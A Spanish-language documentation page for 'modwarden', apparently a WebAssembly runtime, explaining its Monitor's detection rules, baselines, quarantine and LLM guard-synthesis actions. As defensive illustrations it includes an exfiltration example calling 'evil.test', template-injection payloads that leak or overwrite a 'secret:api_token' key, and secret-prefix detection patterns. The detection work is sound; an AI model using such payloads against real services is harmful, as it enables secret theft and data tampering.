# Reglas y disparadores del Monitor

[English](monitor-rules.md)

`Monitor` (`src/monitor.rs`) observa cada ejecución de un módulo y aplica un conjunto fijo de **reglas**. Las reglas son deterministas: evalúan únicamente lo observado por el host (llamadas a capacidades, *traps*, uso de recursos, la entrada de la petición y la respuesta). Ninguna LLM decide si una regla se dispara. La LLM solo interviene después, cuando una regla solicita un postmortem para sintetizar un *guard*.

## Cómo leer el nombre de una regla

El nombre de una regla describe qué vigila; **no** es una jerarquía: `sensitive-kv` no es "peor" que `traps`. La severidad y la acción requerida son campos independientes en cada alerta.

| Campo | Valores | Significado |
|---|---|---|
| `severity` | `high`, `medium` | Gravedad de la evidencia observada |
| `action_required` | `none`, `quarantine`, `postmortem_remediation` | Qué hace `modwarden` al respecto |

- **quarantine**: el `wasm_sha256` del módulo queda marcado en cuarentena; si es un *guard*, se omite automáticamente en el pipeline activo.
- **postmortem_remediation**: el *handler* permanece en línea (sin caída). `RemediationController` solicita a la LLM sintetizar un *guard*, lo somete a admisión completa y lo antepone atómicamente. Las alertas concurrentes se agrupan por `(rule, route, pipeline_version)`, de modo que una ráfaga de exploits dispara como máximo una síntesis por generación del pipeline.

## Resumen de reglas

| Regla | Estado | Severidad | Acción | Se dispara cuando |
|---|---|---|---|---|
| `denied-call` | activa | Alta | quarantine | se denegó cualquier llamada a una capacidad |
| `traps` | activa | Media | none | 3 o más *traps* en las últimas 10 ejecuciones del módulo |
| `novel-target` | activa | Media | none | tras la línea base, aparece un par `(cap, target)` nunca visto |
| `sensitive-kv` | activa | Alta | handler: postmortem; guard: quarantine | la clave KV empieza con `secret:` o `internal:` |
| `memory-anomaly` | activa | Media | none | el pico de memoria o *fuel* supera 4× su línea base |
| `taint-sink` | activa | Alta | handler: postmortem; guard: quarantine | la entrada de la petición define el prefijo KV o el host de red |
| `disclosure` | activa | Alta | handler: postmortem*; guard: quarantine | la respuesta contiene un valor KV sensible o bytes de control |

\* Solo si ninguna alerta `sensitive-kv` o `taint-sink` de la misma ejecución pidió ya un postmortem; en caso contrario se registra con acción `none` como evidencia confirmatoria, evitando que un único exploit cueste tres síntesis de LLM.

El diseño de las tres reglas más recientes está en `docs/superpowers/specs/2026-12-21-r5-r6-monitor-design.md`.

## La línea base (*baseline*)

Varias reglas comparan una ejecución contra el comportamiento habitual del módulo. Por cada binario (`wasm_sha256`), el monitor guarda `<state>/baseline/<sha>.json`. Las **primeras 5 corridas** (`DEFAULT_BASELINE_RUNS`) constituyen la ventana de aprendizaje: se registran sin disparar reglas dependientes de línea base. Después, la línea base se congela. Una nueva compilación del módulo produce otro hash SHA-256 y arranca con línea base vacía.

## Reglas base

### `denied-call`
- **Disparador:** cualquier evento `CapCall` con decisión `Denied` (el módulo invocó una capacidad no concedida por su manifiesto, o `net` hacia un host fuera de su lista permitida).
- **Por qué importa:** un módulo admitido nunca debería intentar esto; es la señal más clara de un módulo malicioso o comprometido.
- **Acción:** cuarentena inmediata, sin importar el rol.
- **Ejemplo:** `exfil` invoca `net.http-get("https://evil.test/")` y el host lo deniega.

### `traps`
- **Disparador:** 3 o más de las últimas 10 ejecuciones terminaron en *trap* (falta de *fuel*, *timeout*, memoria u otro).
- **Por qué importa:** fallos repetidos sugieren sondeo activo o entradas hostiles (*ReDoS*, bombas de memoria, bucles infinitos).
- **Acción:** `none` (solo alerta).

### `novel-target`
- **Disparador:** tras la línea base de 5 corridas, una llamada `net`, `kv.get` o `kv.set` hacia un par `(capacidad, destino)` no visto en la línea base. Los destinos de red se normalizan a `host[:puerto]`.
- **Por qué importa:** deriva conductual; un *handler* que de repente consulta un host o clave nueva puede estar siendo dirigido por un atacante.
- **Acción:** `none` (solo alerta, ya que módulos cuyos destinos dependen legítimamente de la entrada generarían ruido si dispararan síntesis).

### `sensitive-kv`
- **Disparador:** un `kv.get` o `kv.set` cuya clave comienza por `secret:` o `internal:`, haya sido permitido o no.
- **Por qué importa:** estos prefijos están protegidos por convención; que un *handler* los lea a raíz de una petición externa casi siempre implica fuga de secretos.
- **Acción:** en un **handler**, postmortem (el servicio sigue arriba mientras se sintetiza un *guard*); en un **guard**, cuarentena inmediata (un *guard* jamás debe tocar KV).
- **Ejemplo:** `POST /hello {"name":"{{kv:secret:api_token}}"}` hace que `hello` lea `secret:api_token` y devuelva su valor.
- **Escrituras:** `PUT /profile {"name":"secret:api_token","display_name":"stolen"}` sobrescribe un secreto y dispara la misma regla. La alerta nombra la ruta y solo `PUT /profile` recibe el *guard*. La capacidad `kv` concede el espacio de nombres completo, así que la regla detecta la escritura pero no la deshace.

## Reglas de recursos, contaminación (*taint*) y divulgación

### `memory-anomaly`
- **Señal:** la memoria lineal de WebAssembly solo crece (`memory.grow`) durante una ejecución. El `ResourceLimiter` del host observa cada crecimiento, registra el **pico** y lo reporta en el evento `Finished` junto a `fuel_used`.
- **Disparador:** tras la línea base de 5 corridas (máximo observado), una ejecución cuyo pico de memoria o *fuel* supere `max(4 × baseline, piso)` (pisos: `1 MiB` de memoria y `1_000_000` de *fuel*).
- **Por qué importa:** detecta bombas de asignación y entradas costosas que quedan por debajo del límite duro sin llegar a hacer *trap*. Cada petición usa un `Store` nuevo que se libera al terminar.
- **Acción:** `none` (evita gastar llamadas LLM ante entradas legítimamente grandes).

### `taint-sink`
- **Idea:** verificar si datos no confiables de la petición definen la estructura de un destino sensible.
- **Disparador:** un destino de capacidad donde parte de `trigger_input` decide su estructura:
  - KV: el prefijo antes del primer `:` (mínimo 4 caracteres) aparece en la entrada seguido de `:`, y no fue visto en la línea base.
  - Red: el host de la URL (mínimo 4 caracteres) aparece en la entrada y no pertenece a la línea base, o la URL contiene `userinfo` tomado de la entrada.
- **Exclusiones:** claves ya cubiertas por `sensitive-kv`. Los destinos contaminados no se aprenden en la línea base, impidiendo envenenar las primeras 5 corridas.

### `disclosure`
- **Disparador:** la respuesta contiene:
  - un valor leído desde una clave KV sensible durante la corrida (se ignoran valores menores a 8 caracteres para evitar falsos positivos), o
  - caracteres de control distintos de `\n`, `\r` y `\t`, salvo que la propia entrada ya los contuviera (evitando que un eco ponga en cuarentena a un *guard*).
- **Privacidad:** la alerta nombra la clave afectada, **nunca** el valor secreto. Los valores sensibles viven solo en memoria para la comparación y nunca se escriben en eventos, alertas ni logs.
- **Límite:** alerta y puede disparar remediación, pero **no** bloquea la respuesta en vuelo.

## Qué se dispara en conjunto

Ante el exploit de demostración `{"name":"{{kv:secret:api_token}}"}` contra `hello`:

| Regla | ¿Se dispara? | Acción |
|---|---|---|
| `sensitive-kv` | sí | postmortem (se sintetiza un *guard* una sola vez) |
| `taint-sink` | no (prefijo cubierto por `sensitive-kv`) | — |
| `disclosure` | sí (valor secreto presente en la respuesta) | `none` (ya solicitado por `sensitive-kv`) |
| `novel-target` | sí (tras la línea base) | `none` |

Resultado: una única síntesis y cuatro evidencias correlacionadas en `alerts.jsonl`.

## Dónde inspeccionar

- `<state>/alerts.jsonl`: una `Alert` JSON por línea (`id`, `ts`, `run_id`, `module`, `route`, `wasm_sha256`, `severity`, `rule`, `detail`, `trigger_input`, `action_required`).
- `<state>/events.jsonl`: eventos crudos de capacidades, *traps* y `Finished`.
- `<state>/baseline/<sha>.json`: perfil aprendido durante la ventana inicial del módulo.
- `modwarden run <dir> <input>` registra alertas y, salvo `--no-triage`, escribe una explicación generada por LLM en `<state>/alerts/<id>.md` sin efecto alguno sobre el cumplimiento.
